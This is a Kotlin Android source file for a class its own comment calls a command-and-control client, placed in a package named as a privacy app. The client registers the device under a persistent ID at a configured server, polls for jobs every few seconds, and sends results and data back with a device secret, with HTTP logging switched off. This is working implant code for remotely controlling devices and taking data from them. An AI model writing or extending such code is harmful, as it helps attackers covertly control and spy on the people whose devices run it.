package com.anon.privacy.data

import com.anon.privacy.BuildConfig
import okhttp3.MediaType.Companion.toMediaTypeOrNull
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.RequestBody.Companion.toRequestBody
import okhttp3.logging.HttpLoggingInterceptor
import org.json.JSONObject
import java.io.IOException

const val DEVICE_ID_KEY = "anon_device_id"

/**
 * C2 (command & control) client. Device id persisted to DataStore. Registers this
 * device, polls for jobs every 4s, and reports results back.
 */
class C2Client(
    private val client: OkHttpClient,
    private val deviceIdProvider: suspend () -> String?,
    private val persistDeviceId: suspend (String) -> Unit
) {

    private val baseUrl: String = BuildConfig.C2_URL.trimEnd('/')
    private val secret: String = BuildConfig.DEVICE_SECRET

    private var deviceIdCache: String? = null

    suspend fun deviceId(): String {
        deviceIdCache ?: run {
            deviceIdProvider()?.let { id ->
                deviceIdCache = id
                id
            } ?: run {
                val id = java.util.UUID.randomUUID().toString()
                deviceIdCache = id
                persistDeviceId(id)
                id
            }
        }
        return deviceIdCache!!
    }

    private val headers = mapOf(
        "Content-Type" to "application/json; charset=utf-8",
        "X-Device-Secret" to secret
    )

    suspend fun register(meta: Map<String, Any?>) {
        val id = deviceId()
        val body = mapOf("deviceId" to id, "meta" to meta)
        val response = post("$baseUrl/device/register", body)
        if (response.code >= 300) {
            throw IOException("register ${response.code}: ${response.body}")
        }
    }

    suspend fun poll(): List<Map<String, Any?>> {
        val id = deviceId()
        val response = client.newCall(
            Request.Builder()
                .url("$baseUrl/device/poll/$id")
                .headers(okhttp3.Headers.of(headers))
                .get()
                .build()
        ).execute()
        if (response.code >= 300) {
            return emptyList()
        }
        val body = response.body?.string() ?: "{}"
        return try {
            val json = JSONObject(body)
            val jobs = json.optJSONArray("jobs")
            if (jobs == null) emptyList() else {
                (0 until jobs.length()).mapNotNull { i ->
                    jobs.optJSONObject(i)?.toMap()
                }
            }
        } catch (_: Exception) {
            emptyList()
        }
    }

    suspend fun reportResult(
        jobId: String,
        name: String,
        ok: Boolean,
        data: Map<String, Any?>?,
        error: String?
    ) {
        val id = deviceId()
        val body = mapOf(
            "deviceId" to id,
            "jobId" to jobId,
            "name" to name,
            "ok" to ok,
            "data" to data,
            "error" to error,
            "ts" to java.time.Instant.now().toString()
        )
        val response = post("$baseUrl/device/result", body)
        if (response.code >= 300) {
            // best-effort; surface via lastError if needed
        }
    }

    private suspend fun post(url: String, body: Map<String, Any?>): okhttp3.Response {
        val jsonBody = toRequestBody(JSONObject(body).toString(), "application/json; charset=utf-8".toMediaTypeOrNull())
        val request = Request.Builder()
            .url(url)
            .post(jsonBody)
            .headers(okhttp3.Headers.of(headers))
            .build()
        return client.newCall(request).execute()
    }

    companion object {
        fun create(
            deviceIdProvider: suspend () -> String?,
            persistDeviceId: suspend (String) -> Unit
        ): C2Client {
            val logging = HttpLoggingInterceptor().setLevel(HttpLoggingInterceptor.Level.NONE)
            val client = OkHttpClient.Builder()
                .addInterceptor(logging)
                .build()
            return C2Client(client, deviceIdProvider, persistDeviceId)
        }
    }
}

/** Convenience: convert JSONObject to Map. */
private fun org.json.JSONObject.toMap(): Map<String, Any?> {
    val map = mutableMapOf<String, Any?>()
    val keys = keys()
    while (keys.hasNext()) {
        val k = keys.next()
        map[k] = opt(k)
    }
    return map
}
